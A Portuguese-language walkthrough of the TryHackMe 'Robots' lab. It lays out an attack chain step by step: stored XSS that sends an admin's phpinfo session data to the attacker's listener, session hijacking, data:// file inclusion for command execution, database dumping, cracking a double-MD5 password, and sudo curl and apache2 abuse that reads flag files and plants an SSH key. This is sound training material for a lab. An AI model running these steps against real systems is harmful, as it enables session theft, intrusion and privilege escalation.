# Robots

- Sala: [TryHackMe - Robots](https://tryhackme.com/room/robots)
- Categoria: exploração web e sistemas
- Técnicas: XSS armazenado, vazamento de sessão no `phpinfo`, inclusão de `data://`, hash MD5 duplo, regra `sudo` ampla e leitura de arquivo pelo Apache.

## Preparação

Inicie somente a **Lab Machine** e use a Kali local conectada à VPN do TryHackMe. A sala pede até cinco minutos para a VM inicializar. Defina o IP atribuído à sua instância e confirme os serviços e a pista do `robots.txt`:

```bash
export IP='<IP_DA_LAB>'
nmap -Pn -sV -p 22,80,9000 "$IP"
curl -s -H 'Host: robots.thm' "http://$IP/robots.txt"
curl -s -H 'Host: robots.thm' "http://$IP/harm/to/self/"
```

Na instância resolvida, SSH estava em 22, a aplicação PHP em 80 e uma página Apache padrão em 9000. O `robots.txt` aponta para `/harm/to/self/`. Use `Host: robots.thm` nas requisições por IP; o `config.php` da aplicação exige esse nome de host. Os auxiliares Python usam `requests` (`python3 -m pip install requests` em um ambiente virtual, se necessário).

## Tarefa 1, pergunta 1 - What is the value of the user flag?

### Cadastro e sessão administrativa

A página inicial diz que um administrador monitora novos usuários. O cadastro aceita `username` e `date_of_birth`, com a regra pública `md5(username+ddmm)` para a senha inicial. O nome cadastrado é apresentado sem escape ao monitor: uma tag `<script>` no nome cria XSS armazenado. Antes de registrar o usuário, inicie o [listener](scripts/robots_callback.py) na interface **alcançável pela Lab Machine**:

```bash
export VPN_IP='<IP_DA_VPN>'
python3 scripts/robots_callback.py --bind "$VPN_IP" --port 8080 \
  --output ./robots_phpinfo.html
```

Se a Kali WSL usa a VPN do Windows, execute esse listener no Windows, ligado ao IP do adaptador VPN, e grave o HTML em um caminho compartilhado que a Kali possa ler por `/mnt/c/...`. A Kali continua fazendo o reconhecimento e as requisições. O listener serve um JavaScript que, no navegador do administrador, lê `/harm/to/self/server_info.php` e envia o HTML de volta. Essa página expõe o identificador da sessão no campo `HTTP_COOKIE` do `phpinfo`, embora o cookie seja `HttpOnly`.

Em outro terminal, registre o payload com o [auxiliar de cadastro](scripts/robots_register_xss.py). Ele também confirma o login com a senha inicial calculada, sem imprimir essa senha:

```bash
python3 scripts/robots_register_xss.py --ip "$IP" \
  --callback "http://$VPN_IP:8080"
```

O cadastro respondeu `302` na instância analisada. Aguarde o monitor: o listener deve registrar `GET /xss.js` e `POST /exfil`; o segundo grava `robots_phpinfo.html`. Se a VM ainda estiver inicializando, essa visita pode demorar alguns minutos. Guarde o arquivo somente na análise local e informe seu caminho ao [auxiliar do painel](scripts/robots_admin.py):

```bash
export EXFIL='./robots_phpinfo.html'
python3 scripts/robots_admin.py --ip "$IP" --exfil "$EXFIL"
```

O retorno `admin 200 True` confirma que a sessão abre o formulário protegido `admin.php`. O auxiliar extrai o `PHPSESSID` do HTML sem mostrá-lo e usa esse cookie apenas nas requisições ao IP da sua Lab Machine.

### Da inclusão de arquivo à conta SSH

O formulário administrativo inclui o valor de `url` como arquivo PHP. O auxiliar envia um `data://text/plain;base64,...` e executa comandos no contêiner sem depender de uma conexão de saída desse contêiner. Confirme o usuário do processo, leia a configuração da aplicação e consulte a tabela de usuários pelo [auxiliar PDO](scripts/robots_query.php):

```bash
python3 scripts/robots_admin.py --ip "$IP" --exfil "$EXFIL" id
python3 scripts/robots_admin.py --ip "$IP" --exfil "$EXFIL" 'cat config.php'
python3 scripts/robots_admin.py --ip "$IP" --exfil "$EXFIL" \
  --php-file scripts/robots_query.php
```

O primeiro comando deve retornar `www-data`. O `config.php` fornece os parâmetros do banco. Como `admin.php` o inclui antes de processar `url`, o código PDO reaproveita essas variáveis e apresenta `username`, `password` e `group` de `users`. Identifique a conta local com grupo `nologin` e copie **seu hash da instância**, sem confundir esse rótulo do aplicativo com uma restrição do SSH.

O código de cadastro aplica MD5 duas vezes antes de armazenar a senha. O [auxiliar de MD5](scripts/robots_double_md5.py) testa todas as combinações `ddmm` e imprime a senha inicial cujo MD5 corresponde ao hash armazenado:

```bash
python3 scripts/robots_double_md5.py <USUARIO_LOCAL> <HASH_DA_TABELA>
ssh <USUARIO_LOCAL>@"$IP"
sudo -l
```

Na VM resolvida, `sudo -l` permitiu executar `/usr/bin/curl 127.0.0.1/*` como outro usuário. O asterisco também aceita argumentos após a primeira URL; `curl` pode então ler um arquivo local com a identidade desse usuário. Mantenha `127.0.0.1/` como **primeiro argumento** do `curl` para corresponder à regra:

```bash
sudo -u <USUARIO_DO_SUDOERS> /usr/bin/curl \
  127.0.0.1/ file:///home/<USUARIO_DO_SUDOERS>/user.txt
```

A saída contém uma página 403 para a primeira URL e a flag para a segunda. Envie a flag da pergunta.

Resposta: `THM{9b1...}`

## Tarefa 1, pergunta 2 - What is the value of the root flag?

Ainda na cadeia SSH, use a mesma regra do `curl` para colocar **uma chave pública temporária** no `authorized_keys` do usuário da flag. Gere a chave na Kali e copie somente a parte pública ao host. Na VM analisada, o subsistema SFTP não aceitou `scp`; a opção `-O` selecionou o protocolo SCP clássico:

```bash
ssh-keygen -q -t ed25519 -N '' -f ./robots_lab_key
scp -O ./robots_lab_key.pub <USUARIO_LOCAL>@"$IP":/tmp/robots_lab_key.pub
```

No SSH do usuário local, use a mesma primeira URL exigida pelo `sudoers`. A saída da página 403 vai para um arquivo temporário e a chave pública vai para o segundo destino:

```bash
sudo -u <USUARIO_DO_SUDOERS> /usr/bin/curl \
  127.0.0.1/ file:///tmp/robots_lab_key.pub \
  -o /tmp/robots403 -o /home/<USUARIO_DO_SUDOERS>/.ssh/authorized_keys
```

Volte à Kali e entre com a chave como o usuário da flag. `sudo -l` mostra que ele pode executar `/usr/sbin/apache2` como root sem senha. A opção `-C` injeta diretivas na configuração, e `-t` apenas testa essa configuração. Ao incluir `/root/root.txt`, o Apache tenta interpretar a flag como diretiva e a imprime no erro, sem precisar iniciar outro servidor:

```bash
ssh -i ./robots_lab_key -o IdentitiesOnly=yes \
  <USUARIO_DO_SUDOERS>@"$IP"
sudo -l
sudo /usr/sbin/apache2 \
  -C 'Define APACHE_RUN_DIR /tmp' \
  -C 'Include /root/root.txt' -t 2>&1
```

Envie a flag de root. Encerre a Lab Machine, pare o listener e exclua o HTML com a sessão, as chaves temporárias e os demais artefatos locais usados na análise.

Resposta: `THM{2a2...}`

## Arquivos auxiliares

- [robots_callback.py](scripts/robots_callback.py): serve o JavaScript de teste e grava o HTML retornado pelo navegador do monitor administrativo.
- [robots_register_xss.py](scripts/robots_register_xss.py): cadastra o nome com XSS e confirma a senha inicial calculada pela regra da página.
- [robots_admin.py](scripts/robots_admin.py): extrai a sessão do HTML local e interage com o formulário de inclusão do painel administrativo.
- [robots_query.php](scripts/robots_query.php): consulta a tabela `users` com a configuração carregada pela aplicação.
- [robots_double_md5.py](scripts/robots_double_md5.py): identifica a combinação de dia e mês correspondente ao hash armazenado.
